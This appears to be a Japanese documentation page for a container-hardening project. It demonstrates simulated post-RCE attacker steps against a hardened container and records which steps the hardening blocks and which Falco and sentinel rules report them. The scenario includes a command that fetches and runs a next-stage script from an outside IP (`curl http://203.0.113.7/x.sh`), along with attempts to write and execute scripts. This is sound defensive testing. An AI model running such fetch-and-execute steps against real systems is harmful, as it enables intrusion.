# 検知の実証：HardBase コンテナへの RCE

[English](detection-demo.md)

> このテストは遮断を有効にせずに行ったもので、使ったサービスはリポジトリに含まれません。遮断を有効にした様子と、
> 手元で試せるデモは [README](../README.ja.md#攻撃を止める様子を見る) にあります。

このページでは、**わざと脆弱にした**サービスを HardBase が守る様子を示し、硬化が何を止め、監視側が
何を報告するかを取得します。以下のログはすべて、本リポジトリで実際に取得した出力です。

> **実際に行ったこと。** 本物のバッファオーバーフローのエクスプロイトは**書いても実行してもいません**。
> 使い捨てのサービスに HTTP エンドポイントを用意し、それを叩くと、メモリ破壊による RCE の *後* に
> 攻撃者のペイロードが行う動作（`curl` で次段取得、`echo` でスクリプトを書いて実行）を直接実行します。
> このテストの目的は、侵入後の動作に対する防御と検知の確認であって、エクスプロイト成立そのものでは
> ありません。脆弱なサービスは出荷イメージには**含まれません** — HardBase の製品リポジトリに、
> 意図的なコマンド実行エンドポイントを置くべきではありません。

## シナリオ

メモリ破壊バグ経由で攻撃者が既に RCE に成功している前提とします（この段階は再現しません）。
ペイロードはよくある侵入後の手口を試し、それをエンドポイントが直接実行します。

1. **次の段階をダウンロードする** — `curl http://203.0.113.7/x.sh`（だめなら `/bin/sh` に切り替え）。
2. **コードをディスクに書いて実行する** — `/app`、`/etc`、そして `/tmp` に `echo` でスクリプトを
   書き、実行する。

サービスは普通の HardBase コンテナとして動きます。`base-static` 上、読み取り専用ルート、
capabilities 全削除、`no-new-privileges`、`/tmp` は `noexec,nosuid,nodev` — フルスタックの
サンプルが使う `x-hardening` プロファイルそのものです。

## 硬化の働き

ペイロードが各手順の結果を報告します。稼働中のコンテナから取得：

```text
[BLOCKED] exec curl http://203.0.113.7/x.sh -> exec: "curl": executable file not found in $PATH
[BLOCKED] exec /bin/sh -c 'id'              -> fork/exec /bin/sh: no such file or directory
[BLOCKED] write code to /app/x.sh           -> open /app/x.sh: read-only file system
[BLOCKED] write code to /etc/x.sh           -> open /etc/x.sh: read-only file system
[RAN]     write code to /tmp/x.sh           -> ok
[BLOCKED] exec /tmp/x.sh                     -> fork/exec /tmp/x.sh: permission denied
```

![HardBase コンテナ内で RCE ペイロードが各段階で止められる様子](assets/detection-proof.png)

| 攻撃者の手順 | 結果 | 理由 |
| --- | --- | --- |
| `exec curl …` | 失敗 | イメージに `curl` がない |
| `exec /bin/sh …` | 失敗 | イメージにシェルがない |
| `/app`・`/etc` への書き込み | 失敗 | 読み取り専用ルート |
| `/tmp` への書き込み | **成功** | `/tmp` だけが書き込める（tmpfs） |
| `exec /tmp/x.sh` | 失敗 | `/tmp` は `noexec` でマウント |

攻撃者ができる唯一のこと — `/tmp` へのファイル書き込み — も、どこにもつながりません。そのファイルは
実行できず、コンテナを再起動すれば消えます。次の段階も、シェルも取れず、何も残らず、何も実行
できません。

## 監視側の報告

監視は2つのレイヤーに分かれ、どちらがどの段階を見るかが重要です。

- **sentinel** は **Docker のイベントストリーム**（enforcer 経由）を読みます。
  Docker API 上の操作（`docker exec`、`docker run`）は見えますが、**実行中プロセスの内部**は見えません。
- **Falco** は **カーネルのシステムコール**を読みます。コンテナ内部のペイロード動作（サービスプロセスが
  発行する `execve`/`open`）を見られる唯一のレイヤーです。

### 段階ごとの対応

凡例：**実機で確認済み** = 今回のテストで実際にイベントを取得できた。**ルール検証済み** = 捉える
ルールは存在し読み込めるが、この環境では Falco の eBPF プローブが起動できず、実アラートは取得して
いない（下記の注記参照）。

| ペイロードの手順 | 阻止したもの | 報告するルール | レイヤー | この環境での状態 |
| --- | --- | --- | --- | --- |
| `exec curl …`（失敗） | curl不在 | `HardBase Failed Exec`（error） | Falco | ルール検証済み |
| `exec /bin/sh …`（失敗） | シェル不在 | `HardBase Failed Exec`（error） | Falco | ルール検証済み |
| write `/app/x.sh`（失敗） | 読み取り専用 | `HardBase Denied Write`（warning） | Falco | ルール検証済み |
| write `/etc/x.sh`（失敗） | 読み取り専用 | `HardBase Denied Write`（warning） | Falco | ルール検証済み |
| write `/tmp/x.sh`（成功） | —（/tmpは許可） | *通知なし — 設計どおり*（/tmpは`writable`） | — | 該当なし |
| `exec /tmp/x.sh`（失敗） | /tmpが`noexec` | `HardBase Failed Exec`（error） | Falco | ルール検証済み |

対応についての注記：

- **失敗した `execve`**（curl不在・シェル不在・/tmpのnoexec）は `HardBase Failed Exec` が捉えます
  （失敗 `execve`＝`evt.rawres < 0` を条件）。critical の `HardBase Fileless Or Tmp Execution` は
  `/tmp` からの**成功した**実行だけで発報します。今回は失敗したので、適用されるのは `Failed Exec` です。
- **読み取り専用に拒否された書き込み**は、新しい `HardBase Denied Write` ルール（書き込み目的の `open` が
  `EROFS` で失敗）が捉えます。これが無いと通知は出ません。既定の `Unexpected File Write` は、許可外パスへの
  **成功した**書き込みだけを対象にするためです（`open_write` マクロは有効な fd を要求）。つまりこの段階は
  従来「防御はするが無通知」でしたが、新ルールで拒否された試み自体を可視化します。

これらのルールは [`policies/falco/hardbase_rules.yaml`](../policies/falco/hardbase_rules.yaml) に収録・生成され、
Falco の既定ルールセットと一緒に問題なく読み込まれます。

```text
/etc/falco/rules.d/hardbase_rules.yaml | schema validation: ok
/etc/falco/rules.d/hardbase_rules.yaml: Ok, with warnings
```

### 実機で取得できた sentinel イベント

上記のペイロード手順はコンテナ内部なので sentinel には見えません。sentinel が実機で報告したのは、
**別に行ったホスト側の操作** — Docker アクセスを持つ運用者による `docker exec`／`docker run` — です。
コマンドがシェルや curl の不在で失敗しても、sentinel は Docker API の呼び出し自体を見るため発報します。

```json
{"type":"detection.container_exec","severity":"high","source":"docker","rule":"exec-into-container",
 "message":"Unexpected exec into a HardBase container: vuln-demo","process":{"cmdline":"/bin/sh "}}
{"type":"detection.container_exec","severity":"high","source":"docker","rule":"exec-into-container",
 "container":{"name":"vuln-demo"},"process":{"cmdline":"/tmp/x.sh "}}
{"type":"detection.hardening_violation","severity":"high","source":"docker",
 "container":{"name":"demo-violation"},
 "details":{"violations":"rootfs_writable,runs_as_root,no_new_privileges_missing"}}
```

フルスタックのサンプルに対して実機で取得した様子です。運用者がシェル、続いて `curl` を（いずれも
`docker exec` で）試し、さらに硬化を外したイメージを起動すると、各操作が `sentinel` のストリームに
現れます。

![docker exec の試行と硬化違反をリアルタイムに報告する sentinel](assets/demo.gif)

つまり、`high` の sentinel アラートは**ホスト側の `docker exec`／`docker run`** に対応するもので、
コンテナ内部のペイロードに対するものではありません。内部の各段階の検知は Falco の担当です（上の表）。

## 検知の送り先：SIEM

すべての検知 — sentinel 自身のものも Falco のものも — は sentinel を通って同じ送り先に届きます。

```text
Falco（コンテナ内部）  --HTTP POST-->  sentinel:2801/falco
sentinel（Dockerイベント）------------>  sentinel
                                          |  OCSF風の共通形式に正規化
                                          +--> stdout（JSON Lines）
                                          +--> syslog （RFC 5424: udp / tcp / tls）
                                          +--> webhook（raw JSON または Splunk HEC）
```

Falco はアラートを sentinel に POST し、sentinel はそれを `detection.runtime` として再送し、設定済みの
全出力先へ同時にファンアウトします（`MIN_SEVERITY` で足切り）。送り先は `.env` で設定します
（`SYSLOG_ADDR`、`WEBHOOK_URL`／`WEBHOOK_AUTH`／`WEBHOOK_FORMAT`、`MIN_SEVERITY`）。この経路は
`make test-logging` で検証済みで、`detection.*` が syslog（TCP）と Webhook の両方へ届くことを確認しています。

## テスト環境についての正直な注記

このテストに使ったクラウドコンテナでは、Falco のカーネルプローブを **起動できませんでした**。
modern eBPF エンジンはロックメモリ上限の引き上げを必要としますが、このサンドボックスはそれを
許可しません：

```text
Opening 'syscall' source with modern BPF probe.
[libs]: libpman: unable to bump RLIMIT_MEMLOCK to RLIM_INFINITY (errno: 1 | message: Operation not permitted)
An error occurred in an event source, forcing termination...
Error: unable to configure the libpman state.
```

したがって、この環境では：

- **実機で確認済み：** 上記の硬化の結果と、`sentinel` の `detection.container_exec` および
  `detection.hardening_violation` イベント（Docker のイベントストリーム由来で eBPF は不要）。
- **ルール検証済みのみ：** 段階別の表にある Falco ルールすべて — `HardBase Failed Exec` と新規の
  `HardBase Denied Write`。構文と読み込みは検証済みですが、内部段階の実アラート取得には、eBPF/BTF 対応
  （カーネル 5.8+）で特権コンテナを起動できる通常の Linux ホストが必要で、そこで
  `docker compose --profile falco up -d` により有効になります。これらが実トラフィックで発報する様子は
  未確認で、表にもそのとおり記しています。

## 再現方法

eBPF が使える Linux ホストで、`base-static` イメージに同じ `x-hardening` プロファイルを付けた
コマンド実行エンドポイント付きの小さなサービスを用意し、Falco を有効にしてエンドポイントを
叩きます。

```sh
cd examples/full-stack
docker compose --profile falco up -d
# 脆弱なエンドポイントを叩いてから：
docker compose logs sentinel | grep detection   # exec・硬化違反
docker compose logs falco                        # コンテナ内部の exec 失敗 / 書き込み拒否アラート
```
